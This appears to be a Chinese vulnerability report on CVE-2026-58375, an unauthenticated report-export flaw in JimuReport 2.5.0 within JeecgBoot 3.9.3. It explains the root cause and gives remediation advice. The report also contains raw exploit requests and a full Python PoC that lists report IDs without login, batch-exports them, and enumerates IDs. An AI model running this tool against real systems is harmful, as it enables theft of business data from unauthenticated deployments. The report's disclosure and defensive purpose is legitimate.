---
title: "JimuReport未授权导出漏洞报告_CVE-2026-58375_2026-08-17"
slug: auv6pdsghtgyenut
doc_id: 281693123
category: "代码审计"
path: "代码审计 / 开源项目审计 / jeecg boot"
created: 2026-08-17 09:52
updated: 2026-08-17 10:42
words: 13674
yuque: https://www.yuque.com/jiangyueshi-xoot8/eptvim/auv6pdsghtgyenut
---
# JimuReport 未授权报表导出漏洞（CVE-2026-58375）专项报告
## 1. 漏洞概述
| 项目 | 内容 |
| --- | --- |
| 漏洞名称 | JimuReport 自动化导出接口未授权访问 |
| CVE 编号 | CVE-2026-58375 |
| 风险等级 | **严重（Critical）** |
| 受影响组件 | `jimureport-spring-boot4-starter:2.5.0`（JeecgBoot 3.9.3 内置） |
| 受影响接口 | `POST /jmreport/auto/export`（另有 `/jmreport/excelQueryByTemplate`、`/jmreport/query/report/folder/template`、`/jmreport/verificationToken`、`/jmreport/img/**` 等免登录端点） |
| 漏洞类型 | 未授权访问 / 认证绕过导致的数据泄露 |
| 危害 | 未认证攻击者可导出系统中任意报表（含报表 SQL 查询结果），造成业务数据泄露，并可能引发资源消耗、邮件滥用、文件写入等连锁风险 |
| 复现环境 | JeecgBoot 3.9.3 / Spring Boot 4.1.0 / Java 17 / MySQL 5.7 / Redis |
| 结论 | **本地动态复现成立：全程无 token，成功下载真实报表 ZIP（内含 PDF）** |


## 2. 漏洞原理
### 2.1 鉴权链路的三个缺口
1. **JimuReport 自身免登录注解**：`JimuReportAutoController` 的 `POST /jmreport/auto/export` 标注 `@JimuNoLoginRequired`（已通过 `javap -v` 反编译确认），`JimuReportTokenInterceptor.preHandle` 对带该注解的请求直接跳过 token 校验。
2. **Shiro 全量放行**：`ShiroConfig.java` 将 `/jmreport/**` 配置为 `anon`，即框架层不做任何登录鉴权。
3. **该接口属于 API/自动化通道**：设计上用于定时任务与第三方系统调用（控制器将 `exportFrom` 固定为 `api`，旧替代接口返回“该接口已停用，请使用 /jmreport/auto/export”），请求体模型 `JimuReportAutoExportVO` 虽设计了 `token` 字段，但未在入口校验。

### 2.2 请求体模型（反编译确认）
`JimuReportAutoExportVO` 字段：`exportLogId`、`exportType`、`reportIds(List)`、`reportParams(List)`、`receiverEmail`、`exportFrom/fromId/fromName`、`batchNo`、`domain`、`token`、`fileSyncPath`、`fileSyncedPath`。

内层 `JimuReportAutoExportVO$a` 字段：`id`（报表 ID）、`params(Map)`、`exportType`、`fileName`、`sheetId`。

> 注意：内层报表 ID 的 JSON 字段名是 `id`，不是 `reportId`；导出类型需在每一项内传 `exportType`（pdf/excel/word），否则 `exportMore` 不生成文件。
>

### 2.3 服务端校验链（反编译确认）
`JimuReportAutoServiceImpl.autoExport` 依次校验：`reportParams/reportIds` 非空 → `receiverEmail/exportFrom` → `exportType`（默认 PDF）→ 插件域配置，**全程不校验登录态**。随后由 `IJmReportExportService.exportMore` 执行真实报表渲染：按报表模板执行 SQL 查询 → 生成 pdf/excel/word → 打包 ZIP 返回。

## 3. 复现环境
本地已验证环境：

| 组件 | 版本/配置 |
| --- | --- |
| JeecgBoot | 3.9.3（`jeecg-system-start` 全量打包 jar） |
| Spring Boot | 4.1.0 |
| Java | 17（`E:\java\jdk17`） |
| MySQL | 5.7.26（phpStudy，库 `jeecgboot`，账号 `jeecgboot/moonlight`） |
| Redis | 3.0.504（127.0.0.1:6379） |
| 服务地址 | `http://127.0.0.1:8089/jeecg-boot` |
| 报表数据 | `jimu_report` 表 36 张报表（ID 为数字型，可枚举） |


环境准备要点（已在本地完成，供复现者参考）：

1. 导入 `jeecg-boot/db/jeecgboot-mysql-5.7.sql` 并授权 `jeecgboot` 账号（含 `SELECT ON performance_schema.*`，否则 Flyway 启动失败）；
2. `jimu_report_export_log` 表补列 `export_from/from_id/err_msg`（jar 2.5.0 比基础 SQL 新）；
3. `jimu_report_data_source` 中的数据源指向本机可用库与账号（原基础数据写死 root/root）；
4. 导出输出目录可写（本地为 `F:/codeAudit/jmreport_export`，可在 `jeecg.jmreport.automate.export.download-path` 配置）。

## 4. 复现步骤
### 报表ID导出
直接访问接口，name参数为空表示全量导出

```powershell
GET /jeecg-boot/jmreport/query/report/folder/template?name=&pageNo=1&pageSize=5
```

### 步骤一：指纹确认（未认证）
直连后端（不要走前端 3100 端口，前端无此路由）：

```http
POST /jeecg-boot/jmreport/auto/export
Content-Type: application/json

{}
```

预期响应（无 token，返回业务层错误而非 401）：

```json
{"code":500,"message":"请选择需要导出的报表","result":null,"success":false,"timestamp":...}
```

对照组（真正需要登录的接口）：

```http
GET /jeecg-boot/sys/user/list?pageNo=1&pageSize=1
```

预期：`401`。两者对比即可证明 `auto/export` 未受登录保护。

### 步骤二：构造导出请求（核心 PoC）
从数据库取得任一报表 ID（本地示例 `1110348597759606784`，报表名“测试报表0730”，SQL 查 `sys_log`）：

```http
POST /jeecg-boot/jmreport/auto/export
Content-Type: application/json

{
  "reportParams": [
    {
      "id": "1110348597759606784",
      "params": {},
      "exportType": "pdf"
    }
  ],
  "exportType": "pdf",
  "exportFrom": "pc"
}
```

预期响应：`HTTP 200`，响应体为 ZIP 文件（`PK\x03\x04` 开头），内含 `{batchNo}/1_{报表名}.pdf`。

### 步骤三：保存并验证文件
将响应体保存为 zip 并解压，确认 PDF 可正常打开且包含报表查询数据（本地实例中 PDF 大小 28,640 字节，内容为 `sys_log` 按日统计）。

## 5. Poc
### 5.1 python
```powershell
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
test PoC - JimuReport 2.5.0 未授权报表导出 (JeecgBoot 3.9.3)

漏洞链路:
  1. ShiroConfig 将 /jmreport/** 配置为 anon, 框架层不做登录鉴权
  2. JimuReportAutoController 的 POST /jmreport/auto/export 标注 @JimuNoLoginRequired
  3. JimuReportTokenInterceptor 对该注解直接跳过 token 校验
  => 未认证攻击者可导出系统中任意报表(含报表 SQL 查询结果), 响应为 ZIP

报表 ID 获取(真实场景, 免登录):
  GET /jmreport/query/report/folder/template?name=&pageNo=1&pageSize=100
  -> 返回全部报表模板(id + name), 无需枚举; ID 可能是 19 位雪花数字或 32 位 MD5

仅限本地测试/授权环境使用, 严禁用于未授权目标。

依赖: 仅 Python 3.6+ 标准库 (urllib / zipfile / json), 无需 pip install。

用法:
  # 1) 指纹确认: 无 token 请求空 JSON, 应返回业务错误(code=500)而非 401
  python jmreport_auto_export_poc.py --check

  # 2) 免登录拉取全部报表 ID 列表 (可保存为文件)
  python jmreport_auto_export_poc.py --list-ids --ids-out ids.txt

  # 3) 按 ID 列表批量导出 (ZIP 保存到 out-dir)
  python jmreport_auto_export_poc.py --ids 928540173805338624,907480464532770816 --out-dir exported/
  python jmreport_auto_export_poc.py --ids-file ids.txt --out-dir exported/

  # 4) 单报表导出 + 解压验证
  python jmreport_auto_export_poc.py -i 1110348597759606784 -o export.zip --extract-dir extracted/

  # 5) 枚举报表 ID (仅对数字型雪花 ID 有意义, 谨慎使用)
  python jmreport_auto_export_poc.py --enum-start 1 --enum-end 200 --out-dir enum/
"""

import argparse
import io
import json
import os
import posixpath
import ssl
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
import zipfile


EP_EXPORT = "/jmreport/auto/export"
EP_TEMPLATE = "/jmreport/query/report/folder/template"


def _stdout_utf8():
    """Windows 控制台默认 GBK, 尽量以 UTF-8 输出, 避免中文乱码。"""
    try:
        sys.stdout.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass


def http_request(url, data=None, timeout=120, insecure=False):
    """发送 HTTP 请求并返回 (status, headers, body_bytes)。

    关键: body 始终按字节处理, 绝不经过文本/编码转换,
    否则二进制 ZIP 会被替换成 0x3F('?') 而损坏 (见 test.zip 教训)。
    """
    req = urllib.request.Request(url, data=data, method="POST" if data is not None else "GET")
    req.add_header("User-Agent", "test-poc")
    if data is not None:
        req.add_header("Content-Type", "application/json;charset=UTF-8")
    ctx = None
    if insecure:
        ctx = ssl._create_unverified_context()
    try:
        with urllib.request.urlopen(req, timeout=timeout, context=ctx) as resp:
            return resp.status, dict(resp.headers), resp.read()
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read()
    except urllib.error.URLError as e:
        raise SystemExit("[!] 请求失败: %s" % e.reason)


def fingerprint(base, insecure=False):
    """指纹: 无 token 请求空 JSON, 应得到业务层错误而不是 401。"""
    print("[*] 指纹: POST %s%s (无 token, 空 JSON)" % (base, EP_EXPORT))
    status, _, body = http_request(base + EP_EXPORT, b"{}", timeout=20, insecure=insecure)
    text = body.decode("utf-8", "replace")
    print("    响应: HTTP %d" % status)
    print("    body: %s" % text[:200])

    print("[*] 对照组: GET %s/sys/user/list (无 token, 正常需鉴权接口)" % base)
    cstatus, _, _ = http_request(base + "/sys/user/list?pageNo=1&pageSize=1",
                                 timeout=20, insecure=insecure)
    print("    响应: HTTP %d" % cstatus)

    vulnerable = status == 200 and '"success":false' in text
    control_ok = cstatus in (401, 403)
    print("[*] 结论: %s" % ("存在未授权导出漏洞" if vulnerable else "目标表现不符合预期, 请人工确认"))
    if vulnerable and not control_ok:
        print("    (注意: 对照组未返回 401, 可能部署了网关级统一鉴权, 该端点实际不可直接访问)")
    return vulnerable


def list_templates(base, insecure=False, page_size=100, ids_out=None):
    """免登录拉取全部报表模板 ID 列表 (GET /jmreport/query/report/folder/template)。"""
    print("[*] 拉取模板列表: GET %s%s (无 token, name 为空匹配全部)" % (base, EP_TEMPLATE))
    page = 1
    records = []
    while True:
        qs = urllib.parse.urlencode({"name": "", "pageNo": page, "pageSize": page_size})
        status, _, data = http_request(base + EP_TEMPLATE + "?" + qs,
                                       timeout=30, insecure=insecure)
        if status != 200:
            print("[!] HTTP %d, 接口不可用" % status)
            break
        try:
            j = json.loads(data.decode("utf-8", "replace"))
        except Exception:
            print("[!] 非 JSON 响应: %s" % data[:200])
            break
        if not j.get("success") or j.get("code") != 200:
            print("[!] 业务错误: %s" % j.get("message"))
            break
        result = j.get("result") or {}
        recs = result.get("records") or []
        records.extend(recs)
        pages = result.get("pages") or 1
        print("    第 %d 页: +%d 条 (total=%s)" % (page, len(recs), result.get("total")))
        if page >= pages or not recs:
            break
        page += 1

    print("\n[+] 共获取 %d 个报表模板:" % len(records))
    for r in records:
        print("    %s  |  %s  |  code=%s" % (r.get("id"), r.get("name"), r.get("code")))
    if ids_out:
        with open(ids_out, "w", encoding="utf-8") as f:
            for r in records:
                f.write(str(r.get("id")) + "\n")
        print("[+] ID 列表已保存: %s (每行一个, 可配合 --ids-file 使用)" % ids_out)
    return records


def build_payload(report_id, export_type):
    return {
        "reportParams": [
            {
                "id": str(report_id),          # 注意: 内层报表 ID 字段名是 id, 不是 reportId
                "params": {},
                "exportType": export_type,     # pdf / excel / word
            }
        ],
        "exportType": export_type,
        "exportFrom": "pc",
    }


def export_report(base, report_id, export_type, out_path=None, extract_dir=None,
                  insecure=False, timeout=180):
    """免登录导出报表, 响应体为 ZIP。返回 (ok, info_dict)。"""
    payload = build_payload(report_id, export_type)
    body = json.dumps(payload, ensure_ascii=False).encode("utf-8")
    print("[*] 利用: POST %s%s (无 token, 报表ID=%s, 类型=%s)"
          % (base, EP_EXPORT, report_id, export_type))

    status, headers, data = http_request(base + EP_EXPORT, body, timeout=timeout, insecure=insecure)
    ctype = headers.get("Content-Type", "")

    # 业务错误(如报表ID不存在)会返回 JSON
    if "json" in ctype or data[:1] == b"{":
        try:
            j = json.loads(data.decode("utf-8", "replace"))
            print("    响应: HTTP %d JSON: success=%s code=%s message=%s"
                  % (status, j.get("success"), j.get("code"), j.get("message")))
        except Exception:
            print("    响应: HTTP %d JSON(解析失败): %s" % (status, data[:200]))
        return False, {}

    print("    响应: HTTP %d Content-Type=%s size=%d 头=%s"
          % (status, ctype, len(data), data[:4].hex()))

    if not data.startswith(b"PK\x03\x04"):
        print("[!] 响应不是 ZIP (缺少 PK\\x03\\x04 头), 可能被网关/代理拦截")
        return False, {}

    if out_path is None:
        out_path = "poc_%s_%s.zip" % (export_type, report_id)
    with open(out_path, "wb") as f:
        f.write(data)
    print("    已保存: %s" % out_path)

    info = {"zip_path": out_path, "entries": [], "pdf_path": None, "pdf_size": 0}
    try:
        with zipfile.ZipFile(io.BytesIO(data)) as z:
            for n in z.namelist():
                info["entries"].append(n)
                if n.lower().endswith(".pdf"):
                    info["pdf_path"] = n
            print("    ZIP 条目:")
            for n in info["entries"]:
                print("      - %s" % n)
            if info["pdf_path"]:
                pdf_bytes = z.read(info["pdf_path"])
                info["pdf_size"] = len(pdf_bytes)
                print("    PDF 校验: %s (%d 字节), 文件头=%s"
                      % (info["pdf_path"], info["pdf_size"], pdf_bytes[:5]))
                if not pdf_bytes.startswith(b"%PDF"):
                    print("[!] 条目不是合法 PDF")
    except zipfile.BadZipFile as e:
        print("[!] ZIP 解析失败: %s" % e)
        return False, info

    if extract_dir:
        os.makedirs(extract_dir, exist_ok=True)
        with zipfile.ZipFile(io.BytesIO(data)) as z:
            for n in z.namelist():
                safe = posixpath.normpath(n.replace("\\", "/"))
                if safe.startswith("..") or safe.startswith("/") or ".." in safe.split("/"):
                    print("[!] 跳过不安全条目: %s" % n)
                    continue
                target = os.path.join(extract_dir, *safe.split("/"))
                os.makedirs(os.path.dirname(target), exist_ok=True)
                with open(target, "wb") as f:
                    f.write(z.read(n))
        print("    已解压至: %s" % extract_dir)
    return True, info


def batch_export(base, ids, export_type, out_dir, extract_dir=None,
                 insecure=False, timeout=120, sleep=0.2):
    """按 ID 列表批量导出, 每个 ID 保存为 <out_dir>/<id>.zip。"""
    os.makedirs(out_dir, exist_ok=True)
    results = []
    for rid in ids:
        rid = str(rid).strip()
        if not rid or rid.startswith("#"):
            continue
        out = os.path.join(out_dir, "%s.zip" % rid)
        ok, info = export_report(base, rid, export_type, out_path=out,
                                 extract_dir=extract_dir, insecure=insecure, timeout=timeout)
        results.append((rid, ok, (info or {}).get("pdf_path")))
        time.sleep(sleep)
    ok_count = sum(1 for _, ok, _ in results if ok)
    print("\n[+] 批量导出完成: 成功 %d/%d" % (ok_count, len(results)))
    for rid, ok, pdf in results:
        print("    %s -> %s  %s" % (rid, "OK" if ok else "FAIL", pdf or ""))
    return ok_count


def enum_ids(base, start, end, export_type, out_dir, insecure=False, sleep=0.3):
    """枚举数字型报表 ID (仅限授权测试, 注意频率与范围)。"""
    os.makedirs(out_dir, exist_ok=True)
    found = []
    for rid in range(start, end + 1):
        out = os.path.join(out_dir, "id_%s.zip" % rid)
        ok, info = export_report(base, rid, export_type, out_path=out,
                                 insecure=insecure, timeout=60)
        if ok:
            found.append((rid, info["pdf_path"]))
        time.sleep(sleep)
    print("\n[+] 枚举完成, 成功 %d 个:" % len(found))
    for rid, pdf in found:
        print("    ID=%s -> %s" % (rid, pdf))


def load_ids(args):
    """从 --ids 或 --ids-file 读取 ID 列表。"""
    if args.ids:
        return [x.strip() for x in args.ids.split(",") if x.strip()]
    if args.ids_file:
        with open(args.ids_file, "r", encoding="utf-8") as f:
            return [ln.strip() for ln in f
                    if ln.strip() and not ln.strip().startswith("#")]
    return None


def main():
    _stdout_utf8()
    ap = argparse.ArgumentParser(
        description="test JimuReport 2.5.0 未授权报表导出 PoC (仅限授权测试)")
    ap.add_argument("-u", "--url", default="http://127.0.0.1:8080/jeecg-boot",
                    help="JeecgBoot 后端地址, 默认 http://127.0.0.1:8080/jeecg-boot")
    ap.add_argument("--check", action="store_true", help="仅做未授权指纹检测")
    ap.add_argument("--list-ids", action="store_true",
                    help="免登录拉取全部报表模板 ID 列表 (GET /jmreport/query/report/folder/template)")
    ap.add_argument("--ids", default=None, help="逗号分隔的报表 ID 列表, 批量导出")
    ap.add_argument("--ids-file", default=None, help="从文件读取 ID 列表(每行一个), 批量导出")
    ap.add_argument("--ids-out", default=None,
                    help="--list-ids 时把 ID 列表保存到该文件(每行一个)")
    ap.add_argument("-i", "--id", default="1110348597759606784",
                    help="单个报表 ID (内层字段名为 id, 默认 1110348597759606784)")
    ap.add_argument("-t", "--type", default="pdf", choices=["pdf", "excel", "word"],
                    help="导出类型, 默认 pdf")
    ap.add_argument("-o", "--out", default=None, help="单个导出 ZIP 保存路径, 默认自动命名")
    ap.add_argument("--extract-dir", default=None, help="将 ZIP 解压到该目录验证")
    ap.add_argument("--out-dir", default="poc_output",
                    help="批量导出/枚举输出目录, 默认 poc_output")
    ap.add_argument("--enum-start", type=int, default=None, help="枚举报表 ID 起始(含)")
    ap.add_argument("--enum-end", type=int, default=None, help="枚举报表 ID 结束(含)")
    ap.add_argument("--sleep", type=float, default=0.2,
                    help="批量/枚举间隔秒, 默认 0.2")
    ap.add_argument("--timeout", type=int, default=120,
                    help="单次导出请求超时秒, 默认 120")
    ap.add_argument("--insecure", action="store_true", help="跳过 HTTPS 证书校验")
    args = ap.parse_args()

    base = args.url.rstrip("/")
    print("=== test JimuReport 未授权导出 PoC ===")
    print("[*] 目标: %s" % base)

    if args.check:
        return 0 if fingerprint(base, args.insecure) else 1

    if args.list_ids:
        records = list_templates(base, args.insecure, ids_out=args.ids_out)
        return 0 if records else 1

    ids = load_ids(args)
    if ids is not None:
        ok = batch_export(base, ids, args.type, args.out_dir, args.extract_dir,
                          args.insecure, args.timeout, args.sleep)
        return 0 if ok > 0 else 1

    if args.enum_start is not None or args.enum_end is not None:
        s = args.enum_start if args.enum_start is not None else 1
        e = args.enum_end if args.enum_end is not None else s
        enum_ids(base, s, e, args.type, args.out_dir, args.insecure, args.sleep)
        return 0

    ok, _ = export_report(base, args.id, args.type, out_path=args.out,
                          extract_dir=args.extract_dir, insecure=args.insecure,
                          timeout=args.timeout)
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())

```



## 6. 本地验证结果（2026-08-17 实测）
| 测试项 | 结果 |
| --- | --- |
| 无 token POST 空 JSON | 200，业务错误“请选择需要导出的报表” |
| 无 token GET `/sys/user/list`（对照） | 401 |
| 无 token 完整导出 | 200，ZIP 27,829 字节 |
| ZIP 内容 | `20260817155121M8Q7VU/1_测试报表0730.pdf`（28,640 字节，可正常解压） |
| 导出日志 | `jimu_report_export_log` 记录 status=success，download_path=F:\codeAudit\jmreport_export<batchNo>.zip |
| 证据文件 | `F:\codeAudit\jmreport_export\unauth_export_proof.zip`、`F:\codeAudit\jmreport_export\proof_extracted.pdf` |


## 7. 危害分析
1. **报表数据泄露（核心）**：枚举/已知报表 ID 即可导出任意报表及其 SQL 查询结果，真实业务下即敏感数据泄露。
2. **报表模板与数据源信息泄露**：模板含 SQL、字段结构及数据源配置。
3. **触发内部数据源查询**：报表数据集可指向系统内配置的数据源，形成内部数据访问面。
4. **资源消耗/DoS**：高频调用或批量 reportIds 造成数据库与磁盘压力，生成文件可填满磁盘。
5. **邮件滥用**：`receiverEmail` 参数可让服务器向任意邮箱发送附件（配置 SMTP 时）。
6. **文件写入风险**：`fileSyncPath` 与导出路径若校验不严，存在任意文件写入/WebShell 升级可能（取决于部署）。

## 8. 修复建议
按优先级：

1. **P0**：将 `/jmreport/**` 从 Shiro `anon` 中移除，接入统一登录鉴权；在反向代理/WAF 层封锁 `/jmreport/auto/export`、`/jmreport/excelQueryByTemplate` 等免登录端点。
2. **P0**：升级 JimuReport 至修复版本（官方仓库当前无 2.5.1，需跟进；2.5.0 为存在缺陷版本）。
3. **P1**：`auto/export` 增加调用方认证（如 API Key/签名），且按报表归属做数据权限校验。
4. **P1**：限制 `receiverEmail`、`fileSyncPath` 为目标白名单，导出目录隔离并控制产物大小/数量。
5. **P2**：对导出接口做限流与审计，监控异常枚举行为。

## 9. 附注
+ 官方演示站 `https://boot3.jeecg.com/`（后端 `https://api3.boot.jeecg.com/jeecgboot`，版本同为 3.9.3）对**所有请求**（含 login/验证码）返回 401 `token为空`，其前方存在网关级统一鉴权，属运维层缓解，**并非代码修复**；默认部署（无此类网关）下本漏洞依然可利用。
+ 前端（jeecgboot-vue3）无 `/jmreport/auto/export` 路由或调用代码，该接口为 API/自动化专用通道，更说明其不应匿名暴露。
